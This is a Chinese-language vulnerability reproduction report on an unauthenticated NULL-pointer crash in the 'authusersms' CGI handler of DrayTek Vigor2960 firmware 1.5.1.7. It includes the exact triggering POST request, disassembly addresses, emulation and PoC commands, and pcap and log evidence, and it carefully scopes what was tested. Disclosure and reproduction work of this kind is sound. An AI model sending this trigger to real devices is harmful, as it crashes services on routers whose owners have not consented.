# VULN-authusersms-null-deref —— DrayTek Vigor2960 1.5.1.7 未认证 `action=authusersms` 的 HOST 参数空指针解引用（复现报告）

## 1. 结论

**复现结果：PASS**

- 目标：DrayTek Vigor2960，固件 1.5.1.7（revision 8229）；本地仿真镜像 `draytek-vigor2960:1.5.1.7`，镜像 digest `sha256:51d67688c797f6f52c7ec9f2330d9426c5dc80d5236f91e5e725e1699b0925c9`
- 漏洞组件：`/www/cgi-bin/mainfunction.cgi` 的 `authusersms` 处理器（vaddr 0x1cea8）。门户启用（`general_conf.base.status=enable`）时该处理器无需会话；它在 0x1d1e0..0x1d240 用 `strstr(HOST,"http://")` / `strstr(HOST,"https://")` 去剥离 scheme，两者都未命中时 0x1d208 把 `r4` 置 0，随后 0x1d228 的 `ldrb r3,[r2,r4]` 以近 NULL 地址取值 → SIGSEGV
- 触发：未认证 POST `/cgi-bin/mainfunction.cgi`，`action=authusersms&formuserphonenumber=base64(12345678)&custom1=a&custom2=b&custom3=c&URL=http://example.com/&HOST=example.com&rtick=1`（HOST 不含 `http://` / `https://`）
- 可观察现象（对照 → 触发）：
  - 对照：`HOST=http://example.com/` → HTTP 200，347 字节 meta refresh 重定向页；容器 lighttpd 日志的 `signal 11` 行数不变
  - 上下文（门户关闭，`status=disable`）：同一触发请求 → HTTP 500（369 字节 lighttpd 错误页），`signal 11` 行数不变（被状态闸拦下）
  - 触发：门户启用 + `HOST=example.com` → HTTP 200（空正文），容器 lighttpd 日志新增 `qemu: uncaught target signal 11 (Segmentation fault) - core dumped` 与 `2026-12-22 04:13:49: (mod_cgi.c.1316) cleaning up CGI: process died with signal 11`（`signal 11` 行数 4 → 6）
  - 之后 `GET /mobile/index.html` 仍返回 200（lighttpd 存活，仅 CGI 子进程崩溃）
- 证据（本目录）：
  - `evidence/VULN-authusersms-null-deref.pcap` —— 38 帧真实 dumpcap 抓包（sha256 `c96b6f84f3b524b35d0e9cbfa9bb628d71b8cbcb6c50125b581db3e78e2d4761`，见 `evidence/SHA256SUMS`）
  - `poc/vuln-authusersms-null-deref.py` —— 独立可跑 PoC，末行 `REPRO_VERDICT: PASS ...`
  - 本报告
  - `repro-verify.sh` 结论：`REPRO_VERIFY: PASS`

## 2. 前置条件与边界

- 前置条件：门户启用（`general_conf.base.status=enable`）。出厂配置为 `disable`，此时 `uci get general_conf.base.status` 比较失败，处理器在 0x1cfb4 的状态闸处提前返回（实测同一请求为 HTTP 500 / 369 B lighttpd 错误页，不崩溃）。PoC 自己通过容器内 `uci` 设为 `enable`（幂等）
- 该 action 不需要任何会话或口令
- 触发要点：`formuserphonenumber` 必须非 NULL（否则更早退出）；`HOST` 非 NULL 且同时不含 `http://` 与 `https://`
- 不在本报告范围：设备级 DoS / 重启（实测 lighttpd 存活，不重启）、其它处理器里的同类 `strstr` 用法、真机

## 3. 复现环境

- 固件：DrayTek Vigor2960 `1.5.1.7_Beta`（revision 8229）；镜像 `draytek-vigor2960:1.5.1.7`
- 架构：ARM 32-bit（qemu-user 仿真），vendor lighttpd（mod_cgi 调 `mainfunction.cgi`，chroot `/fw`）
- 启动：`docker run -d --name vigor2960-1517 -p 127.0.0.1:18096:80 draytek-vigor2960:1.5.1.7`（本次实际用容器 `vigor2960-rv3`、宿主端口 18123，抓包 filter `tcp port 18123`）
- 容器内改动（PoC 幂等自备）：`chroot /fw /sbin/uci set general_conf.base.status=enable; chroot /fw /sbin/uci commit general_conf`
- 崩溃判据取自容器内 vendor 日志 `docker exec <容器> cat /fw/tmp/log/lighttpd/lighttpd.out` 中 `signal 11` 行的 before/after 增量（基线可能非 0，本次运行前已有 4 行）

## 4. 复现步骤（可重跑）

```bash
KIT=/home/kali/ai/vul/kit
PROJ=/home/kali/ai/draytek_vigor2960_1.5.1.7
IMG=$(docker images --format '{{.Repository}}:{{.Tag}}' | grep ':1.5.1.7$' | head -1)
docker rm -f vigor2960-1517 2>/dev/null
docker run -d --name vigor2960-1517 -p 127.0.0.1:18096:80 "$IMG"
until curl -s --noproxy '*' -o /dev/null -w '%{http_code}' \
      http://127.0.0.1:18096/mobile/index.html | grep -q 200; do sleep 1; done
VIGOR_CONTAINER=vigor2960-1517 bash "$KIT/scripts/repro-verify.sh" \
     "$PROJ/poc/vuln-authusersms-null-deref.py" \
     --target http://127.0.0.1:18096 --cve VULN-authusersms-null-deref \
     --project "$PROJ" --capture-port 18096 --update-manifest --timeout 180
docker rm -f vigor2960-1517
```

PoC 用法：`REPRO_NONCE=RV-xxx python3 poc/vuln-authusersms-null-deref.py --target http://127.0.0.1:18096`
（`REPRO_NONCE` 由 `repro-verify.sh` 注入；PoC 把它放进每个请求的 `X-Repro-Nonce` 头）。
本次实际运行：容器 `vigor2960-rv3`，`--target http://127.0.0.1:18123`，抓包 filter `tcp port 18123`。

## 5. 判定依据（证据）

### 5.1 PCAP

- 文件：`evidence/VULN-authusersms-null-deref.pcap`，38 帧，sha256 `c96b6f84f3b524b35d0e9cbfa9bb628d71b8cbcb6c50125b581db3e78e2d4761`
- 本次运行 nonce：`RV-6db649cee2a1109f6508cd1c`（见 `MANIFEST.json`；PCAP 原始字节检索到 3 次，即三个请求的 `X-Repro-Nonce` 头）；`verified_at`：`2026-12-22T04:15:59Z`（见 `MANIFEST.json`）
- 抓包溯源（`evidence/MAP.tsv` 行）：iface=`any`，filter=`tcp port 18123`，started_at=`2026-12-22T04:13:35Z`，stopped_at=`2026-12-22T04:13:51Z`，tag=`rv-VULN-authusersms-null-deref-1797912815-2536985`；MAP.tsv 该行 nonce 列已按 MANIFEST.json 对齐为本次运行 nonce `RV-6db649cee2a1109f6508cd1c`
- 复核：`capinfos evidence/VULN-authusersms-null-deref.pcap`；`grep -a 'RV-6db649cee2a1109f6508cd1c' evidence/VULN-authusersms-null-deref.pcap`
- 逐流摘要（`tshark -r evidence/VULN-authusersms-null-deref.pcap -Y 'http.request.method' -T fields -e frame.number -e http.request.method -e http.request.uri`）：

| 帧 | 请求 | 响应 |
|---|---|---|
| 6 | POST `/cgi-bin/mainfunction.cgi`（对照：`HOST=http://example.com/`） | 10: 200，347 B meta-refresh |
| 20 | POST `/cgi-bin/mainfunction.cgi`（上下文：门户 `status=disable` + `HOST=example.com`） | 22: 500，369 B lighttpd 错误页 |
| 32 | POST `/cgi-bin/mainfunction.cgi`（触发：门户 `enable` + `HOST=example.com`） | 34: 200，0 B |

（说明：每个 POST 在抓包里拆成两段——请求头帧与 `application/x-www-form-urlencoded` 正文帧；PoC 最后那条 `GET /mobile/index.html` 存活探测在抓包停止时尚未落盘，未出现在 PCAP 里，但 PoC 输出里记录了 `HTTP 200 len=9776`。）

### 5.2 关键响应 / 日志

- 对照（`HOST=http://example.com/`，门户启用）：HTTP 200，正文 347 字节，含 `<meta http-equiv="refresh" content="0;url=http://example.com//portal/index.html?...">`；`signal 11` 行数 4 → 4
- 上下文（同一触发请求、门户 `status=disable`）：HTTP 500，369 字节 lighttpd 错误页；`signal 11` 行数 4 → 4（被 0x1cfb4 的状态闸拦下）
- 触发（门户 `enable`、`HOST=example.com`）：HTTP 200，正文 0 字节；`signal 11` 行数 4 → 6，新增行：
  - `qemu: uncaught target signal 11 (Segmentation fault) - core dumped`
  - `2026-12-22 04:13:49: (mod_cgi.c.1316) cleaning up CGI: process died with signal 11`
- 崩溃后 `GET /mobile/index.html` 仍为 HTTP 200（9776 字节）：每请求只杀掉一个 CGI 子进程，lighttpd 继续服务

## 6. 对照与判定标准

| 步骤 | 输入 | 预期 | 实测 |
|---|---|---|---|
| 前提 | 容器内 `uci get general_conf.base.status` | 为 `enable`（PoC 幂等设置） | `enable` |
| 对照 | 门户 enable，`HOST=http://example.com/` | 200 元刷新页，`signal 11` 不增 | HTTP 200 347 B，`signal 11` 4 → 4 |
| 上下文 | 门户 `disable`，`HOST=example.com` | 状态闸拦截（500），`signal 11` 不增 | HTTP 500 369 B，`signal 11` 4 → 4 |
| 触发 | 门户 enable，`HOST=example.com` | 响应为空/500 且日志新增 `signal 11` | HTTP 200 0 B，`signal 11` 4 → 6，日志含 `qemu: uncaught target signal 11` 与 `process died with signal 11` |
| 存活 | 触发后 `GET /mobile/index.html` | 200 | HTTP 200，9776 B |

## 7. 没测 / 未成功的部分（如实边界）

- 只在 Docker + qemu-user 的固件仿真（vendor lighttpd + `mainfunction.cgi`）里验证，未上真机，未测其它固件版本
- 只发单次请求（每次探针一条）；没有做 DoS 循环，也没有观察到设备重启或整机不可用；可见影响只是每个请求杀掉一个 CGI 子进程
- 门户关闭时的状态闸响应，在不同时刻看到过 200 空正文与 500 / 369 B 两种（本报告与 PCAP 里是 500 / 369 B）；判据只用「`signal 11` 行数是否增加」这一条，不依赖闸的响应码
- 一次旁路试验里 `HOST=` 为空字符串也触发了 `signal 11`（strstr 的参数路径不同）；这只是观察，未纳入本报告的判据与 PCAP
- 同一 handler 在带 scheme 的正常路径下把 `HOST` / `URL` 反射进 `<meta http-equiv="refresh">` 的问题另见 `VULN-authusersms-reflected-xss`，本报告不涵盖
- 没有测 `formuserphonenumber` 长度/内容对崩溃点的影响
- hunt 阶段的封存事件在 `../draytek_vigor2960_1.5.1.7_build/hunt/findings/VULN-authusersms-null-deref.md`，与本复现交付互相独立

## 8. 参考

- `mainfunction.cgi` handler `authusersms` vaddr 0x1cea8；状态闸 0x1cfb4；HOST 处理 0x1d1e0..0x1d240（故障指令 0x1d228 `ldrb r3,[r2,r4]`）；字符串 `"http://"` @0x33ff4、`"https://"` @0x33ffc
- 相关缺陷：`VULN-authusersms-reflected-xss`（同一 handler 的 HOST/URL 反射）、`VULN-login-nullptr-crash`（同文件另一处空指针崩溃）
